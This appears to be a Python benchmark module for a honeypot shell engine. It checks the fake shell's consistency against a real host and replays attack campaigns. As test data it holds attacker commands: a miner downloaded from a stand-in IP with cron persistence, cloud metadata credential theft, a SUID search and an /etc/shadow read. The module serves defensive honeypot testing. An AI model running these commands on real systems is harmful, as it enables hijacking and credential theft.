"""
Measurements: state consistency, replay depth, latency and rule synthesis.

Nothing in this file is a stored result. Every number comes from running commands against a
target. A target is anything with a method run(command) -> text of the terminal: the engine in
this process, the static baseline, or a host behind SSH (benchmarks/run.py). The same probes run
against a real Ubuntu as a control, because a probe that a real host fails would be worthless.
"""
import re
import statistics
import time
from typing import Any, Callable, Dict, List, NamedTuple, Optional, Tuple

from ..deception_engine import HoneypotSession, StaticBaseline
from ..mitre_classifier import ActiveDefenseRuleSynthesizer, MITRESequenceProfiler
from .attack_botnet_simulator import ATTACK_CAMPAIGNS, IMDS, TOKEN, campaign_steps


class Probe(NamedTuple):
    key: str
    title: str
    commands: List[str]
    check: Callable[[List[str]], Any]
    needs: str = ""                          # "cloud": only a cloud host with these services can answer it


def _number(text: str) -> float:
    match = re.search(r"-?\d+(?:\.\d+)?", text)
    return float(match.group(0)) if match else float("nan")


def _lines(text: str) -> List[str]:
    return [line.strip() for line in text.strip().splitlines()]


PROBES: List[Probe] = [
    Probe("write-read", "A file keeps what was written to it", ["echo alpha > /tmp/cs1", "echo beta >> /tmp/cs1", "cat /tmp/cs1"], lambda o: _lines(o[2]) == ["alpha", "beta"]),
    Probe("size", "The listed size follows the content", ["printf 12345 > /tmp/cs2", "wc -c < /tmp/cs2", "ls -l /tmp/cs2"], lambda o: o[1].strip() == "5" and re.search(r"\s5 (?:\w{3} |\d{4}-)", o[2])),
    Probe("mode", "chmod changes the listed mode", ["touch /tmp/cs3; chmod 750 /tmp/cs3", "ls -l /tmp/cs3"], lambda o: o[1].startswith("-rwxr-x---")),
    Probe("umask", "umask decides the mode of new files", ["(umask 077; touch /tmp/cs4)", "ls -l /tmp/cs4"], lambda o: o[1].startswith("-rw-------")),
    Probe("stat", "stat reads size and mode", ["printf 12345 > /tmp/cs19; chmod 640 /tmp/cs19", "stat -c '%s %a' /tmp/cs19"], lambda o: o[1].strip() == "5 640"),
    Probe("directory", "cd and pwd follow new directories", ["mkdir -p /tmp/cs5/a/b && cd /tmp/cs5/a/b && pwd", "cd .. && pwd", "cd /"], lambda o: o[0].strip() == "/tmp/cs5/a/b" and o[1].strip() == "/tmp/cs5/a"),
    Probe("delete", "A deleted file is gone", ["touch /tmp/cs6; rm /tmp/cs6; ls /tmp/cs6"], lambda o: "No such file or directory" in o[0]),
    Probe("move", "mv moves the content", ["echo kept > /tmp/cs7; mv /tmp/cs7 /tmp/cs7b; cat /tmp/cs7b; cat /tmp/cs7"], lambda o: _lines(o[0])[0] == "kept" and "No such file" in o[0]),
    Probe("symlink", "A symbolic link leads to its target", ["ln -sf /etc/hostname /tmp/cs8; readlink /tmp/cs8; cat /tmp/cs8", "cat /etc/hostname"], lambda o: _lines(o[0]) == ["/etc/hostname", o[1].strip()]),
    Probe("archive", "tar packs and unpacks real content", ["echo packed > /tmp/cs9; tar -C /tmp -czf /tmp/cs9.tgz cs9; rm /tmp/cs9; tar -C /tmp -xzf /tmp/cs9.tgz; cat /tmp/cs9"], lambda o: o[0].strip() == "packed"),
    Probe("checksum", "sha256sum is correct", ["printf hello | sha256sum"], lambda o: o[0].startswith("2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824")),
    Probe("base64", "base64 encodes and decodes", ["printf hello | base64; echo aGVsbG8= | base64 -d"], lambda o: _lines(o[0]) == ["aGVsbG8=", "hello"]),
    Probe("sed", "sed changes a file in place", ["echo port=22 > /tmp/cs10; sed -i 's/22/2222/' /tmp/cs10; cat /tmp/cs10"], lambda o: o[0].strip() == "port=2222"),
    Probe("pipeline", "A pipeline of four programs works", ["printf 'b\\na\\nb\\n' | sort | uniq -c | sort -rn | head -1"], lambda o: o[0].split() == ["2", "b"]),
    Probe("awk", "awk reads the user list", ["awk -F: '$3==0{print $1}' /etc/passwd"], lambda o: _lines(o[0])[:1] == ["root"]),
    Probe("arithmetic", "The shell calculates", ["echo $((6*7)) $(echo 42)"], lambda o: o[0].strip() == "42 42"),
    Probe("loop", "A for loop runs", ["for i in 1 2 3; do echo n$i; done"], lambda o: _lines(o[0]) == ["n1", "n2", "n3"]),
    Probe("condition", "File tests give the right answer", ["[ -f /etc/passwd ] && echo yes || echo no; [ -f /etc/nofile ] && echo yes || echo no"], lambda o: _lines(o[0]) == ["yes", "no"]),
    Probe("function", "A shell function takes arguments", ['f() { echo "got $1"; }; f 7'], lambda o: o[0].strip() == "got 7"),
    Probe("status", "Exit codes are right", ["false; echo $?; nosuchcmd_77 2>/dev/null; echo $?"], lambda o: _lines(o[0]) == ["1", "127"]),
    Probe("redirect", "Errors go to the second stream", ["ls /nofile_77 2>/dev/null; echo quiet; ls /nofile_77 2>&1 | wc -l"], lambda o: _lines(o[0]) == ["quiet", "1"]),
    Probe("variable", "A variable survives to the next command", ["CSX=blue", 'echo "$CSX"'], lambda o: o[1].strip() == "blue"),
    Probe("expansion", "Parameter expansion cuts and replaces", ["CSY=blue; echo ${CSY:0:2} ${CSY/blue/red} ${CSZ:-none}"], lambda o: o[0].strip() == "bl red none"),
    Probe("environment", "Exported variables reach a child shell", ["export CSA=1; env | grep ^CSA=; bash -c 'echo child $CSA'"], lambda o: _lines(o[0]) == ["CSA=1", "child 1"]),
    Probe("heredoc", "A here document is expanded", ["cat > /tmp/cs11 <<EOF\nuser $(id -u)\nEOF", "cat /tmp/cs11", "id -u"], lambda o: o[1].strip() == "user " + o[2].strip()),
    Probe("script", "A new script runs with its argument", ["printf '#!/bin/bash\\necho run $1\\n' > /tmp/cs12.sh; chmod +x /tmp/cs12.sh; /tmp/cs12.sh ok"], lambda o: o[0].strip() == "run ok"),
    Probe("not-executable", "A script without the x bit is refused", ["echo 'echo hi' > /tmp/cs13.sh; /tmp/cs13.sh; echo $?"], lambda o: "Permission denied" in o[0] and _lines(o[0])[-1] == "126"),
    Probe("find", "find sees a new file", ["touch /tmp/cs14.marker; find /tmp -name 'cs14.*' 2>/dev/null"], lambda o: o[0].strip() == "/tmp/cs14.marker"),
    Probe("grep", "grep -r finds new text", ["mkdir -p /tmp/cs15; echo needle_31 > /tmp/cs15/hay; grep -rl needle_31 /tmp/cs15"], lambda o: o[0].strip() == "/tmp/cs15/hay"),
    Probe("identity", "whoami, id and $HOME agree", ["whoami", "id -un", "grep \"^$(whoami):\" /etc/passwd | cut -d: -f6", "echo ~"], lambda o: o[0].strip() == o[1].strip() and o[2].strip() == o[3].strip()),
    Probe("host-name", "Three sources give the same host name", ["hostname", "cat /etc/hostname", "uname -n"], lambda o: o[0].strip() and len({x.strip() for x in o}) == 1),
    Probe("cpu", "nproc and /proc/cpuinfo agree", ["nproc", "grep -c ^processor /proc/cpuinfo"], lambda o: _number(o[0]) == _number(o[1]) > 0),
    Probe("memory", "free and /proc/meminfo agree", ["grep MemTotal /proc/meminfo", "free -k | grep Mem"], lambda o: _number(o[0]) == _number(o[1]) > 0),
    Probe("kernel", "uname and /proc/version agree", ["uname -r", "cat /proc/version"], lambda o: o[0].strip() and o[0].strip() in o[1]),
    Probe("uptime", "The uptime grows with the clock", ["cat /proc/uptime", "sleep 2", "cat /proc/uptime"], lambda o: 1.9 <= _number(o[2]) - _number(o[0]) <= 12),
    Probe("clock", "date moves on", ["date +%s", "sleep 1", "date +%s"], lambda o: 1 <= _number(o[2]) - _number(o[0]) <= 10),
    Probe("file-time", "New files carry the current time", ["date +%H:%M; touch /tmp/cs16; ls -l /tmp/cs16; date +%H:%M"], lambda o: _lines(o[0])[0] in _lines(o[0])[1] or _lines(o[0])[2] in _lines(o[0])[1]),
    Probe("background", "A background job is in the process list", ["sleep 300 &", "ps aux | grep '[s]leep 300'"], lambda o: "sleep 300" in o[1]),
    Probe("kill", "A killed process is gone", ["sleep 301 &", "kill $!; sleep 1", "ps aux | grep -c '[s]leep 301'"], lambda o: _lines(o[2])[-1] == "0"),
    Probe("own-process", "The shell finds itself", ["ps -p $$ -o comm="], lambda o: o[0].strip().lstrip("-") == "bash"),
    Probe("crontab", "A new cron table is stored", ["echo '5 4 * * * /bin/true' | crontab -", "crontab -l"], lambda o: "5 4 * * * /bin/true" in o[1]),
    Probe("new-user", "A new user appears everywhere", ["id svc77", "sudo useradd -m svc77", "id svc77", "grep ^svc77: /etc/passwd | cut -d: -f3"], lambda o: "no such user" in o[0] and f"uid={o[3].strip()}(svc77)" in o[2]),
    Probe("sudo", "sudo changes the user", ["sudo whoami"], lambda o: o[0].strip() == "root"),
    Probe("shadow", "Only root reads the password hashes", ["cat /etc/shadow > /dev/null 2>&1; echo $?", "id -u"], lambda o: (o[0].strip() == "0") == (o[1].strip() == "0")),
    Probe("history", "The history knows the last commands", ["echo marker_5521", "history | grep -c 'echo marker_5521'"], lambda o: _number(o[1]) >= 1),
    Probe("disk", "A 50 MB file takes 50 MB of the disk", ["df -P -k /tmp | tail -1 | awk '{print $3}'", "dd if=/dev/zero of=/tmp/cs18 bs=1M count=50 2>/dev/null; sync", "df -P -k /tmp | tail -1 | awk '{print $3}'", "wc -c < /tmp/cs18"], lambda o: 49000 <= _number(o[2]) - _number(o[0]) <= 60000 and _number(o[3]) == 52428800),
    Probe("python", "Python runs code", ["python3 -c 'print(sum(range(10)))'"], lambda o: o[0].strip() == "45"),
    Probe("metadata", "The metadata service refuses a wrong token and accepts its own", ["curl -s -o /dev/null -w '%{http_code}\\n' -H 'X-aws-ec2-metadata-token: wrong' http://169.254.169.254/latest/meta-data/", "T=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60'); curl -s -H \"X-aws-ec2-metadata-token: $T\" http://169.254.169.254/latest/meta-data/local-ipv4; echo", "hostname -I"], lambda o: o[0].strip() == "401" and o[1].strip() in o[2].split(), "cloud"),
    Probe("service", "A stopped service closes its port", ["systemctl is-active nginx", "sudo systemctl stop nginx", "systemctl is-active nginx", "ss -tln | grep -c ':80 '"], lambda o: o[0].strip() == "active" and o[2].strip() == "inactive" and _lines(o[3])[-1] == "0", "cloud"),
    Probe("container", "A stopped container leaves docker ps", ["sudo docker ps -q | wc -l", "sudo docker stop $(sudo docker ps -q | head -1) > /dev/null", "sudo docker ps -q | wc -l"], lambda o: _number(o[0]) - _number(o[2]) == 1, "cloud"),
    Probe("download", "A downloaded file has its size", ["wget -q http://203.0.113.4/cs17 -O /tmp/cs17; wc -c < /tmp/cs17", "ls -l /tmp/cs17"], lambda o: _number(o[0]) > 0 and o[0].strip() in o[1].split()),
    Probe("firewall", "A new firewall rule is listed", ["sudo iptables -A INPUT -s 192.0.2.99 -j DROP", "sudo iptables -L INPUT -n | grep -c 192.0.2.99"], lambda o: _lines(o[1])[-1] == "1"),
]


def _grows(low: float, high: float) -> Callable[[str], bool]:
    return lambda text: len(_lines(text)) == 2 and low <= _number(_lines(text)[1]) - _number(_lines(text)[0]) <= high


# Four short scenes for the side-by-side view of the benchmark page. A check is a regular expression or a function.
SCENARIOS: Dict[str, Tuple[str, List[Tuple[str, Any]]]] = {
    "recon": ("Survey and a dropped file", [
        ("whoami; id; uname -r", r"^\w+\nuid=\d+\(\w+\).*\n\d+\.\d+"),
        ("find / -perm -4000 2>/dev/null | sort | tail -3", r"(?m)^/usr/bin/\w+$"),
        ("umask 077; echo beacon=on > /tmp/.payload; ls -l /tmp/.payload", r"^-rw------- .* 10 "),
        ("cat /tmp/.payload; sha256sum /tmp/.payload | cut -c1-12", r"^beacon=on\n03c8a7c118b6$")]),
    "metadata": ("Cloud metadata with a session token", [
        (f"TOKEN=$(curl -s -X PUT '{IMDS}/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'); echo ${{#TOKEN}}", r"^56$"),
        (f"curl -s {TOKEN} {IMDS}/meta-data/iam/security-credentials/", r"^[\w.-]+$"),
        (f"curl -s {TOKEN} {IMDS}/meta-data/iam/security-credentials/prod-eks-worker-nodes-role | head -4", r'"Code"\s*:\s*"Success"')]),
    "miner": ("Download, cron entry, background process", [
        ("wget -q http://203.0.113.4/bins/xmrig -O /tmp/xmrig; chmod 755 /tmp/xmrig; ls -l /tmp/xmrig", r"^-rwxr-xr-x .* /tmp/xmrig$"),
        ("echo '*/5 * * * * /tmp/xmrig' | crontab -; crontab -l", r"^\*/5 \* \* \* \* /tmp/xmrig$"),
        ("nohup sleep 600 > /dev/null 2>&1 &", r"^\[1\] \d+$"),
        ("ps aux | grep '[s]leep 600'", r"sleep 600$")]),
    "clock": ("Clocks and counts that have to agree", [
        ("cat /proc/uptime; sleep 2; cat /proc/uptime", _grows(1.9, 5)),
        ("date +%s; sleep 1; date +%s", _grows(1, 4)),
        ("nproc; grep -c ^processor /proc/cpuinfo", _grows(0, 0)),
        ("uname -r; cut -d' ' -f3 /proc/version", lambda text: len(_lines(text)) == 2 and _lines(text)[0] == _lines(text)[1])]),
}


def accepts(check: Any, answer: str) -> bool:
    """None accepts everything, "" an empty answer, a string is a regular expression."""
    if check is None:
        return True
    if callable(check):
        return bool(check(answer))
    return answer.strip() == "" if check == "" else bool(re.search(check, answer))


def play_scenario(key: str, target: Any) -> List[Dict[str, Any]]:
    """The scene on one target: each command with its answer, its time and whether a real host would answer like that."""
    steps = []
    for command, check in SCENARIOS[key][1]:
        started = time.perf_counter()
        try:
            output = target.run(command).strip("\r\n")
        except TimeoutError as problem:
            output = (str(problem).strip() + "\n(no prompt after 15 seconds)").strip()
        spent = getattr(target, "milliseconds", 0.0) or (time.perf_counter() - started) * 1000      # over SSH: what the client measured
        steps.append({"command": command, "output": output, "ok": accepts(check, output), "ms": round(spent, 2)})
    return steps


class EngineTarget:
    """The deception engine in this process."""

    def __init__(self) -> None:
        self.session = HoneypotSession("benchmark")

    def run(self, command: str) -> str:
        return self.session.execute(command).terminal


class StaticTarget:
    def __init__(self) -> None:
        self.session = StaticBaseline()

    def run(self, command: str) -> str:
        return self.session.process_command(command)["terminal"]


def run_probe(probe: Probe, target: Any) -> bool:
    try:
        return bool(probe.check([target.run(command) for command in probe.commands]))
    except (IndexError, ValueError, TimeoutError):
        return False


def percentile(values: List[float], share: float) -> float:
    ordered = sorted(values)
    return ordered[min(len(ordered) - 1, int(len(ordered) * share))]


def summary(values: List[float]) -> Dict[str, float]:
    return {"samples": len(values), "p50": round(percentile(values, 0.50), 3), "p95": round(percentile(values, 0.95), 3), "p99": round(percentile(values, 0.99), 3), "max": round(max(values), 3)}


class BenchmarkEvaluator:
    """Runs the measurements against targets made by a factory, one fresh target per probe and campaign."""

    @staticmethod
    def consistency(factory: Callable[[], Any], only: Optional[Callable[[Probe], bool]] = None) -> Dict[str, Any]:
        results = {probe.key: run_probe(probe, factory()) for probe in PROBES if only is None or only(probe)}
        return {"passed": sum(results.values()), "total": len(results), "failed": [key for key, ok in results.items() if not ok]}

    @staticmethod
    def replay(factory: Callable[[], Any]) -> Dict[str, Any]:
        """How many steps of each campaign pass before the first answer that a real host would not give."""
        campaigns = {}
        for key in ATTACK_CAMPAIGNS:
            target, steps = factory(), campaign_steps(key)
            depth, failed = 0, ""
            for command, expected in steps:
                try:
                    answer = target.run(command).strip("\r\n")
                except TimeoutError as problem:              # a miner runs on: what counts is what it printed
                    answer = str(problem)
                if not accepts(expected, answer):
                    failed = command
                    break
                depth += 1
            campaigns[key] = {"depth": depth, "steps": len(steps), "stopped_at": failed[:120]}
        return {"campaigns": campaigns, "steps_passed": sum(c["depth"] for c in campaigns.values()), "steps_total": sum(c["steps"] for c in campaigns.values()),
                "mean_depth": round(statistics.mean(c["depth"] for c in campaigns.values()), 1), "completed": sum(c["depth"] == c["steps"] for c in campaigns.values())}

    @staticmethod
    def engine(rounds: int = 20) -> Dict[str, Any]:
        """Time per command inside the engine, the classifier and the rule synthesizer, over all campaigns."""
        shell: List[float] = []
        classifier: List[float] = []
        synthesizer: List[float] = []
        rules = with_rules = commands = 0
        for index in range(rounds):
            for campaign in ATTACK_CAMPAIGNS.values():
                session, profiler = HoneypotSession("latency", campaign["attacker_ip"]), MITRESequenceProfiler()
                for command in campaign["commands"]:
                    t0 = time.perf_counter()
                    result = session.execute(command)
                    t1 = time.perf_counter()
                    record = profiler.classify_command(command, campaign["attacker_ip"])
                    t2 = time.perf_counter()
                    made = ActiveDefenseRuleSynthesizer.synthesize_rules(record, result.indicators)
                    t3 = time.perf_counter()
                    shell.append((t1 - t0) * 1000)
                    classifier.append((t2 - t1) * 1000)
                    synthesizer.append((t3 - t2) * 1000)
                    if index == 0:
                        commands += 1
                        rules += made["rule_count"]
                        with_rules += bool(made["rule_count"])
        return {"unit": "ms", "commands": commands, "rounds": rounds, "shell": summary(shell), "classifier": summary(classifier), "rules": summary(synthesizer), "rules_written": rules, "commands_with_rules": with_rules}

    @classmethod
    def quick(cls) -> Dict[str, Any]:
        """The part that needs no other host. It also runs in a browser."""
        return {"chameleonshell": {"consistency": cls.consistency(EngineTarget), "replay": cls.replay(EngineTarget)},
                "static": {"consistency": cls.consistency(StaticTarget), "replay": cls.replay(StaticTarget)}, "engine": cls.engine(rounds=3)}
